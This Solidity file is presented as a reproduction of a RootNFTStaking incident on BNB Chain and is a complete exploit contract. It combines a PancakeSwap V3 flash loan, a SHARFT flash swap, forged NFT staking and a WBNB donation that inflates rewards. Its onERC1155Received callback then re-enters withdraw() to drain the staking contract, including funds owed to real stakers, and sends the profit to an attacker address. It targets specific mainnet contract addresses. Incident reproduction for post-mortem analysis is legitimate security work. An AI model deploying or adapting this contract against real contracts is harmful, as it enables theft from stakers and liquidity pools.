// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-14 RootNFTStaking incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a PancakeSwap V3 flash loan
// supplies the WBNB working capital, so the contract starts empty and the WBNB
// left after everything is repaid is the profit.
//
// RootNFTStaking pays WBNB to ERC-1155 stakers. updatePool() counts every WBNB that
// lands in the contract as fresh reward (accRewardPerShare rises), and withdraw() pays
// pending = staked * accRewardPerShare / 1e12 - rewardDebt, transfers the NFT (an
// ERC-1155 safeTransferFrom that calls the receiver back), and only AFTER that writes
// the new rewardDebt. The receiver re-enters withdraw() while rewardDebt is still stale
// and is paid the inflated reward again, one NFT less each time, draining the contract.
//
// The attacker forges 40 NFTs out of flash-swapped SHARFT, stakes them, sends ~250 WBNB
// in to inflate accRewardPerShare, and calls withdraw(pool, 1); the re-entered withdraws
// repeat the payment until the contract's WBNB (the 250 sent in plus the 7.355 that was
// already owed to real stakers) is gone. The NFTs go back to SHARFT and both loans repay.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IERC1155 {
    function balanceOf(address, uint256) external view returns (uint256);
    function setApprovalForAll(address, bool) external;
}

interface IShard is IERC20 {
    function artId() external view returns (uint256);
    function feeRate() external view returns (uint256);
}

interface IStaking {
    function poolInfo(uint256) external view returns (uint256 artId, uint256 allocationPoints, uint256, uint256);
    function userInfo(uint256, address) external view returns (uint256 amountStaked, uint256 rewardDebt);
    function totalAllocationPoints() external view returns (uint256);
    function deposit(uint256 poolId, uint256 amount) external;
    function withdraw(uint256 poolId, uint256 amount) external;
    function updatePool(uint256 poolId) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouter {
    function getAmountOut(uint256, uint256, uint256) external pure returns (uint256);
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IStaking constant STAKING = IStaking(0x9B64414532837CE2A72c19e4F7DfDaB8d234BEC2);
    IERC1155 constant NFT = IERC1155(0x7Ac8bF2a85F3f6a108c99C783c2229Abd75cC9cf);
    IShard constant SHARFT = IShard(0x8AB5DBC7A52ba9695e9e84f858E3aa8964b11E5c);
    IPair constant PAIR = IPair(0x681026Cb67022C5f3ADca0f4fF68aAd36f1976e9); // token0 = SHARFT, token1 = WBNB
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // USDT/WBNB 0.01%, token1 = WBNB
    uint256 constant NFTS = 40;
    uint256 constant SHARFT_BUY = 0.32 ether;

    uint256 poolId;
    uint256 artId;
    uint256 donation;

    function run() external payable {
        // Approve the NFT so the staking contract and SHARFT can move the forged NFTs.
        NFT.setApprovalForAll(address(STAKING), true);
        NFT.setApprovalForAll(address(SHARFT), true);
        artId = SHARFT.artId();
        while (true) {
            (uint256 id,,,) = STAKING.poolInfo(poolId);
            if (id == artId) break;
            poolId++;
        }

        // Size the WBNB to send in so the re-entered claims drain the contract exactly.
        uint256 stakingWbnb = WBNB.balanceOf(address(STAKING));
        donation = donationFor(stakingWbnb);

        // Flash-borrow the WBNB working capital (donation + SHARFT buy); repaid in the callback.
        FLASH_POOL.flash(address(this), 0, donation + SHARFT_BUY, "");

        // Everything is repaid; the WBNB left on this contract is the drained reward balance.
        uint256 profit = WBNB.balanceOf(address(this));
        WBNB.transfer(ATTACKER, profit);
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL), "flash sender");

        // Buy some SHARFT for the round-trip fees, then flash-swap the rest the forge needs.
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        WBNB.transfer(address(PAIR), SHARFT_BUY);
        PAIR.swap(ROUTER.getAmountOut(SHARFT_BUY, r1, r0), 0, address(this), "");
        uint256 short = NFTS * forgeCost() - SHARFT.balanceOf(address(this));
        PAIR.swap(grossUp(short), 0, address(this), "1");

        // Repay the WBNB flash loan.
        WBNB.transfer(address(FLASH_POOL), donation + SHARFT_BUY + fee1);
    }

    function pancakeCall(address, uint256 borrowed, uint256, bytes calldata) external {
        require(msg.sender == address(PAIR), "pair sender");
        shard(0x2d3ca4e8); // SHARFT -> 40 ROOT NFTs
        STAKING.deposit(poolId, NFTS);
        WBNB.transfer(address(STAKING), donation); // inflates accRewardPerShare: every WBNB in is counted as reward
        STAKING.withdraw(poolId, 1); // VULN: pays the inflated reward, then re-enters via onERC1155Received
        (uint256 staked,) = STAKING.userInfo(poolId, address(this));
        if (staked != 0) STAKING.withdraw(poolId, staked);
        shard(0xc9d7f61f); // NFTs -> SHARFT
        SHARFT.transfer(address(PAIR), grossUp(borrowed * 10000 / 9975 + 1)); // repay the SHARFT flash swap
    }

    // The ROOT NFT calls this in the middle of withdraw(), before rewardDebt is rewritten. While the
    // stale rewardDebt still understates what has been claimed, re-enter and claim the reward again.
    function onERC1155Received(address, address from, uint256, uint256, bytes calldata) external returns (bytes4) {
        if (msg.sender == address(NFT) && from == address(STAKING)) {
            (uint256 staked, uint256 debt) = STAKING.userInfo(poolId, address(this));
            (,,, uint256 acc) = STAKING.poolInfo(poolId);
            if (staked * acc / 1e12 > debt && WBNB.balanceOf(address(STAKING)) != 0) STAKING.withdraw(poolId, 1);
        }
        return this.onERC1155Received.selector;
    }

    // WBNB to send in so the repeated claims add up to the WBNB sent in plus what the contract holds.
    function donationFor(uint256 stakingWbnb) internal returns (uint256 d) {
        STAKING.updatePool(poolId);
        (, uint256 alloc,, uint256 acc) = STAKING.poolInfo(poolId);
        uint256 total = STAKING.totalAllocationPoints();
        uint256 supply = NFT.balanceOf(address(STAKING), artId) + NFTS;
        uint256 debt = NFTS * acc / 1e12;
        for (d = stakingWbnb; d < 100 * stakingWbnb; d = d * 11 / 10) {
            uint256 accAfter = acc + d * alloc / total * 1e12 / supply;
            uint256 claims;
            for (uint256 k = NFTS; k != 0 && k * accAfter / 1e12 > debt; k--) {
                claims += k * accAfter / 1e12 - debt;
            }
            if (claims >= d + stakingWbnb) return d;
        }
        revert("too few NFTs");
    }

    function forgeCost() internal view returns (uint256) {
        (bool ok, bytes memory ret) = address(SHARFT).staticcall(abi.encodeWithSelector(0xf3dd0adc));
        require(ok);
        return abi.decode(ret, (uint256));
    }

    function shard(bytes4 selector) internal {
        (bool ok,) = address(SHARFT).call(abi.encodeWithSelector(selector, NFTS));
        require(ok, "SHARFT call failed");
    }

    function grossUp(uint256 net) internal view returns (uint256) {
        return net * 10000 / (10000 - SHARFT.feeRate()) + 1;
    }
}
